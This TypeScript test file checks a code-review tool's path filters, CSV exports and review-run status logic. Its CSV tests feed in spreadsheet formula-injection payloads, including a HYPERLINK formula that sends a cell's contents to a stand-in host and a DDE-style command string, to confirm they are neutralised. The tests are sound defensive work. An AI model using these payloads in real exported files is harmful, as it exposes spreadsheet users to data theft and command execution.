import { describe, expect, it, vi } from "vitest";
import * as pendingStore from "./pendingPosts";
import type { ReviewRun } from "@heyditto/api-client";
import {
  csvCell,
  draftFromRepository,
  filterCoverageWarning,
  findingsCsv,
  findingsView,
  globMatch,
  healthLine,
  normalizeFinding,
  notPostableReason,
  pathIncluded,
  repositoryHealth,
  resolveConflicts,
  settingsConflicts,
  spendCsv,
  sumUsd,
  withheldExplanation,
} from "./model";

const NOW = Date.parse("2026-09-28T12:00:00Z");
const run = (o: Partial<ReviewRun> = {}): ReviewRun =>
  ({
    id: "run-1",
    repositoryId: "repo-1",
    prNumber: 7,
    headSha: "abcdef1234567",
    status: "completed",
    error: "",
    reviewUrl: "",
    createdAt: new Date(NOW - 3_600_000).toISOString(),
    result: {},
    ...o,
  }) as ReviewRun;

describe("round 11 M2: path filters match exactly as the backend does", () => {
  // Cases from backend pkg/services/codereview/round5_followups_test.go
  // (TestPublicationEnforcesPathFiltersAndMinimumSeverity) and the engine's
  // internal/hosted/triage_test.go (TestPathFiltersIncludeAndExclude), main.
  const cases: [string[], string, boolean][] = [
    [["*.sql", "!migrations/", "src/**/x.ts"], "a/b/q.sql", true],
    [["*.sql", "!migrations/", "src/**/x.ts"], "migrations/1.sql", false],
    [["*.sql", "!migrations/", "src/**/x.ts"], "src/x.ts", true],
    [["*.sql", "!migrations/", "src/**/x.ts"], "src/a/b/x.ts", true],
    [["*.sql", "!migrations/", "src/**/x.ts"], "src/a/y.ts", false],
    [["pkg/**", "docs/**", "!**/*_gen.go"], "pkg/limit.go", true],
    [["pkg/**", "docs/**", "!**/*_gen.go"], "pkg/api_gen.go", false],
    [["pkg/**", "docs/**", "!**/*_gen.go"], "cmd/main.go", false],
    [["pkg/**", "docs/**", "!**/*_gen.go"], "docs/guide.go", true],
    [["!**/*.gen.go", "!docs/", "!*.snap"], "pkg/a.go", true],
    [["!**/*.gen.go", "!docs/", "!*.snap"], "pkg/api/x.gen.go", false],
    [["!**/*.gen.go", "!docs/", "!*.snap"], "docs/guide.md", false],
    [["!**/*.gen.go", "!docs/", "!*.snap"], "ui/__tests__/a.snap", false],
    [["src/**", "!src/vendor/**"], "src/a.ts", true],
    [["src/**", "!src/vendor/**"], "src/deep/b.ts", true],
    [["src/**", "!src/vendor/**"], "src/vendor/x.ts", false],
    [["src/**", "!src/vendor/**"], "scripts/a.ts", false],
  ];
  it.each(cases)("%j on %s → %s", (filters, path, allowed) => {
    expect(pathIncluded(path, filters)).toBe(allowed);
  });

  it("matches a bare name in any directory, a trailing / as everything under it, a leading / as the root", () => {
    expect(globMatch("*.go", "pkg/a.go")).toBe(true);
    expect(globMatch("docs/", "docs/a/b.md")).toBe(true);
    expect(globMatch("/pkg/**", "pkg/x.go")).toBe(true);
    expect(globMatch("pkg/*.go", "pkg/sub/x.go")).toBe(false);
    expect(globMatch("a[b].go", "a[b].go")).toBe(true);
  });

  it("warns only when the backend's matcher really leaves nothing", () => {
    const go = ["pkg/a.go", "pkg/b.go", "cmd/c.go", "internal/d.go", "internal/e.go"];
    expect(filterCoverageWarning(["*.go"], go)).toBe("");
    expect(filterCoverageWarning(["docs/"], ["docs/a.md", "docs/b.md", "src/x.go"])).toBe("");
    expect(filterCoverageWarning(["!*.go"], go)).toMatch(/exclude all 5 files/);
  });
});

describe("round 11 M1: CSV cells a spreadsheet would run are neutralised", () => {
  it("prefixes formula-looking cells with ' and still quotes them", () => {
    expect(csvCell("=1+1")).toBe(`"'=1+1"`);
    expect(csvCell("+cmd")).toBe(`"'+cmd"`);
    expect(csvCell("-2+3")).toBe(`"'-2+3"`);
    expect(csvCell("-cmd")).toBe(`"'-cmd"`);
    expect(csvCell("@evil")).toBe(`"'@evil"`);
    expect(csvCell("\tx")).toBe(`"'\tx"`);
    expect(csvCell("\rx")).toBe(`"'\rx"`);
    expect(csvCell('a "b"')).toBe(`"a ""b"""`);
    expect(csvCell("src/a.go")).toBe(`"src/a.go"`);
  });

  it("never prefixes a number: a plain number is no formula, and amounts are written bare", () => {
    for (const n of ["-0.12", "+5", "-3", "1e-4", "-.5"]) expect(csvCell(n)).toBe(`"${n}"`);
    const line = (costUsd: number, repository: string) =>
      ({
        runId: "r",
        repositoryId: "x",
        date: "2026-09-01T00:00:00Z",
        approximate: false,
        repository,
        prNumber: 1,
        attempt: 1,
        trigger: "Push",
        status: "completed",
        model: "m",
        inputTokens: 1,
        outputTokens: 1,
        reviewInputTokens: null,
        reviewOutputTokens: null,
        verifyModel: "",
        reviewCostUsd: -0.12,
        verifyCostUsd: null,
        verifyInputTokens: null,
        verifyOutputTokens: null,
        costUsd,
        costKnown: true,
        wasted: false,
      }) as never;
    const csv = spendCsv([line(-0.12, "-evil/repo"), line(1.5, "o/r")], "x")
      .trim()
      .split("\n");
    const header = csv[0]!.split(",");
    const at = header.indexOf("cost_usd");
    const cells = (row: string) =>
      row.match(/("[^"]*"|[^,]*)(,|$)/g)!.map((c) => c.replace(/,$/, ""));
    const first = cells(csv[1]!);
    // The amount stays a bare number; only the text cell is neutralised.
    expect(first[at]).toBe("-0.120000");
    expect(first[header.indexOf("review_cost_usd")]).toBe("-0.120000");
    expect(first[header.indexOf("repository")]).toBe(`"'-evil/repo"`);
    expect(csv.slice(1).join("\n")).not.toMatch(/'-?\d/);
    // The rows still add up to the total, unrounded.
    const sum = csv.slice(1, -2).reduce((t, row) => t + Number(cells(row)[at]), 0);
    expect(cells(csv.at(-2)!)[at]).toBe(sum.toFixed(6));
    expect(sum.toFixed(6)).toBe("1.380000");
  });

  it("words Ditto's own @ labels so they need no prefix; other people's text keeps it", () => {
    const row = (trigger: string, startedBy: string) =>
      ({
        runId: "r",
        repositoryId: "x",
        date: "2026-09-01T00:00:00Z",
        approximate: false,
        repository: "o/r",
        prNumber: 1,
        attempt: 1,
        trigger,
        startedBy,
        status: "completed",
        model: "m",
        inputTokens: 1,
        outputTokens: 1,
        reviewInputTokens: null,
        reviewOutputTokens: null,
        verifyModel: "",
        reviewCostUsd: null,
        verifyCostUsd: null,
        verifyInputTokens: null,
        verifyOutputTokens: null,
        costUsd: 0.1,
        costKnown: true,
        wasted: false,
      }) as never;
    const csv = spendCsv(
      [row("@ditto mention", "@jo-park (on GitHub)"), row("Push", "@=cmd|x")],
      "x",
    );
    expect(csv).toContain('"Mention (@ditto)","GitHub user @jo-park"');
    expect(csv).not.toContain("'@ditto");
    expect(csv).not.toContain("'@jo-park");
    // A name someone typed is still neutralised.
    expect(csv).toContain(`"'@=cmd|x"`);
  });

  it("totals are the exact sum of the rows as written, not of the unrounded costs", () => {
    const tiny = (costUsd: number) =>
      ({
        runId: "r",
        repositoryId: "x",
        date: "2026-09-01T00:00:00Z",
        approximate: false,
        repository: "o/r",
        prNumber: 1,
        attempt: 1,
        trigger: "Push",
        status: "completed",
        model: "m",
        inputTokens: 1,
        outputTokens: 1,
        reviewInputTokens: null,
        reviewOutputTokens: null,
        verifyModel: "",
        reviewCostUsd: null,
        verifyCostUsd: null,
        verifyInputTokens: null,
        verifyOutputTokens: null,
        costUsd,
        costKnown: true,
        wasted: false,
      }) as never;
    // Each row writes 0.000000; a sum of the unrounded costs would say 0.000001.
    const lines = [tiny(0.0000004), tiny(0.0000004), tiny(0.0000004)];
    expect(sumUsd(lines)).toBe(0);
    const csv = spendCsv(lines, "x").trim().split("\n");
    expect(csv.at(-2)).toContain(",0.000000,");
    // And a cost nobody recorded stays out.
    expect(sumUsd([{ costUsd: 0.1 }, { costUsd: 9, costKnown: false }, { costUsd: 0.2 }])).toBe(
      0.3,
    );
  });

  it("covers paths, titles and repository names in the findings CSV", () => {
    const r = run({
      result: {
        findings: [
          {
            id: "x",
            path: '=HYPERLINK("https://evil.example/?"&A1,"open").go',
            line: 1,
            severity: "high",
            title: "+cmd|' /C calc'!A0",
            body: "b",
            status: "posted",
            issueKey: "csv_probe",
          },
        ] as never,
      },
    });
    const csv = findingsCsv(findingsView([r], NOW, { days: null, minSeverity: "low" }), {
      "repo-1": "@evil/repo",
    });
    expect(csv).not.toMatch(/(^|,)"[=+\-@]/m);
    expect(csv).toContain(`"'=HYPERLINK(`);
    expect(csv).toContain(`"'+cmd|`);
    expect(csv).toContain(`"'@evil/repo"`);
  });

  it("covers the spend CSV's repository names too", () => {
    const csv = spendCsv(
      [
        {
          runId: "r",
          repositoryId: "x",
          date: "2026-09-01T00:00:00Z",
          approximate: false,
          repository: "=evil/repo",
          prNumber: 1,
          attempt: 1,
          trigger: "Push",
          status: "completed",
          model: "m",
          inputTokens: 1,
          outputTokens: 1,
          reviewInputTokens: null,
          reviewOutputTokens: null,
          verifyModel: "",
          reviewCostUsd: null,
          verifyCostUsd: null,
          verifyInputTokens: null,
          verifyOutputTokens: null,
          costUsd: 0.1,
          costKnown: true,
          wasted: false,
        } as never,
      ],
      "x",
    );
    expect(csv).toContain(`"'=evil/repo"`);
  });
});

describe("round 11 L1: no snapshot, no threshold numbers stated as the run's", () => {
  const withheld = (reason: string, extra: Record<string, unknown> = {}) =>
    normalizeFinding(
      {
        id: "w",
        path: "a.go",
        line: 1,
        body: "b",
        severity: "low",
        status: "withheld",
        withheldReason: reason,
        confidence: 40,
        ...extra,
      } as never,
      0,
    );
  it("gives the reason category only", () => {
    const text = withheldExplanation(withheld("below_confidence"), undefined);
    expect(text).not.toMatch(/\d+%\s*threshold|threshold is now/);
    expect(text).toMatch(/confidence/);
    expect(withheldExplanation(withheld("below_severity"), undefined)).not.toMatch(/is now/);
    expect(withheldExplanation(withheld("comment_limit"), undefined)).not.toMatch(/\d+ inline/);
  });
});

describe("round 11 L2: ordered lists are never merged", () => {
  const base = draftFromRepository({
    fullName: "o/r",
    endpointId: "e",
    budgetCents: 100,
    maxMinutes: 30,
    pathFilters: ["!a/**"],
    pathInstructions: [
      { path: "a/**", instructions: "A", minSeverity: "high" },
      { path: "b/**", instructions: "B", minSeverity: "low" },
    ],
  } as never);
  it("offers Keep both only for path filters, not path instructions", () => {
    const mine = {
      ...base,
      pathInstructions: [base.pathInstructions[1]!, base.pathInstructions[0]!],
      pathFilters: ["!a/**", "!mine/**"],
    };
    const theirs = {
      ...base,
      pathInstructions: [...base.pathInstructions, { path: "c/**", instructions: "C" }],
      pathFilters: ["!a/**", "!theirs/**"],
    };
    const conflicts = settingsConflicts(base, mine, theirs);
    expect(conflicts.find((c) => c.key === "pathInstructions")!.combinable).toBe(false);
    expect(conflicts.find((c) => c.key === "pathFilters")!.combinable).toBe(true);
    // Keep mine keeps my order exactly.
    const resolved = resolveConflicts(base, mine, theirs, { pathInstructions: "mine" });
    expect(resolved.pathInstructions.map((p) => p.path)).toEqual(["b/**", "a/**"]);
    // A "both" choice for an ordered list falls back to mine, never a merge.
    expect(
      resolveConflicts(base, mine, theirs, { pathInstructions: "both" }).pathInstructions.map(
        (p) => p.path,
      ),
    ).toEqual(["b/**", "a/**"]);
  });
});

describe("round 11 L3: health buckets", () => {
  it("counts a fresh queued run as waiting and a stuck running run once", () => {
    const runs = [
      run({ id: "q", status: "queued", createdAt: new Date(NOW - 60_000).toISOString() }),
      run({
        id: "r",
        status: "running",
        createdAt: new Date(NOW - 60 * 60_000).toISOString(),
        startedAt: new Date(NOW - 60 * 60_000).toISOString(),
      }),
    ];
    const health = repositoryHealth(runs, NOW);
    expect(health).toMatchObject({ queued: 1, running: 1, stuck: 1 });
    expect(healthLine(health)).toBe("1 stuck · 1 waiting to start");
    // A stuck queued run is not also "waiting".
    const stuckQueued = repositoryHealth(
      [run({ id: "q2", status: "queued", createdAt: new Date(NOW - 30 * 60_000).toISOString() })],
      NOW,
    );
    expect(healthLine(stuckQueued)).toBe("1 stuck");
  });
});

describe("round 11 L5: 'not available yet' only when the backend can't post at all", () => {
  const withheld = normalizeFinding(
    {
      id: "w",
      path: "a.go",
      line: 1,
      body: "b",
      status: "withheld",
      withheldReason: "below_severity",
      verification: { kind: "verified" },
    } as never,
    0,
  );
  const base = { viewingEarlier: false, stale: false, published: true };
  it("says the backend can't post this one when the capability exists", () => {
    expect(notPostableReason(withheld, { ...base, available: true })).toBe(
      "Ditto can't post this finding.",
    );
    expect(notPostableReason(withheld, { ...base, available: false })).toMatch(
      /isn't available yet/,
    );
    // No evidence either way: nothing claimed about availability.
    expect(notPostableReason(withheld, base)).not.toMatch(/available/);
  });

  it("never posts an unverified finding, for any threshold reason, and says so first", () => {
    for (const withheldReason of ["below_confidence", "below_severity", "comment_limit"])
      for (const verification of [{ kind: "unverified" }, undefined]) {
        const f = normalizeFinding(
          {
            id: "u",
            path: "a.go",
            line: 1,
            body: "b",
            status: "withheld",
            withheldReason,
            confidence: verification ? 58 : 0,
            ...(verification ? { verification } : {}),
          } as never,
          0,
        );
        const why = notPostableReason(f, { ...base, available: true });
        expect(why.startsWith("Ditto couldn't verify this finding, so it can't be posted.")).toBe(
          true,
        );
      }
    // Verified at a low score: not refused for verification.
    const low = normalizeFinding(
      {
        id: "v",
        path: "a.go",
        line: 1,
        body: "b",
        status: "withheld",
        withheldReason: "below_confidence",
        confidence: 58,
        verification: { kind: "verified" },
      } as never,
      0,
    );
    expect(notPostableReason(low, { ...base, available: true })).not.toMatch(/verify/);
  });
});

describe("round 11 M3: a pending post has a wall-clock deadline", () => {
  it("expires at retryAfterMs × 24, at most 3 minutes, and judges only on the backend's word", async () => {
    const store = pendingStore;
    vi.useFakeTimers();
    try {
      vi.setSystemTime(NOW);
      store.markPostPending("c", "run-p", "f1", { retryMs: 5_000 });
      expect(store.pendingPosts()["run-p:f1"]!.until).toBe(NOW + 120_000);
      store.markPostPending("c", "run-p", "f2", { retryMs: 30_000 });
      expect(store.pendingPosts()["run-p:f2"]!.until).toBe(NOW + store.POST_CONFIRM_CAP_MS);
      expect(store.hasPendingPost("run-p")).toBe(true);
      store.settlePostPending("run-p:f1");
      store.settlePostPending("run-p:f2");
      expect(store.hasPendingPost("run-p")).toBe(false);
    } finally {
      store.resetPendingPosts();
      vi.useRealTimers();
    }
    const f = (o: Partial<{ status: string; canPost: boolean; postPending: boolean }>) => ({
      status: "withheld",
      canPost: false,
      postPending: false,
      ...o,
    });
    expect(store.pendingVerdict(f({ status: "posted" }))).toBe("posted");
    expect(store.pendingVerdict(f({ postPending: true }))).toBe("waiting");
    // Not posted only when the backend says it is postable again.
    expect(store.pendingVerdict(f({ canPost: true }))).toBe("postable");
    expect(store.pendingVerdict(f({}))).toBe("unknown");
    expect(store.pendingVerdict(undefined)).toBe("unknown");
  });
});
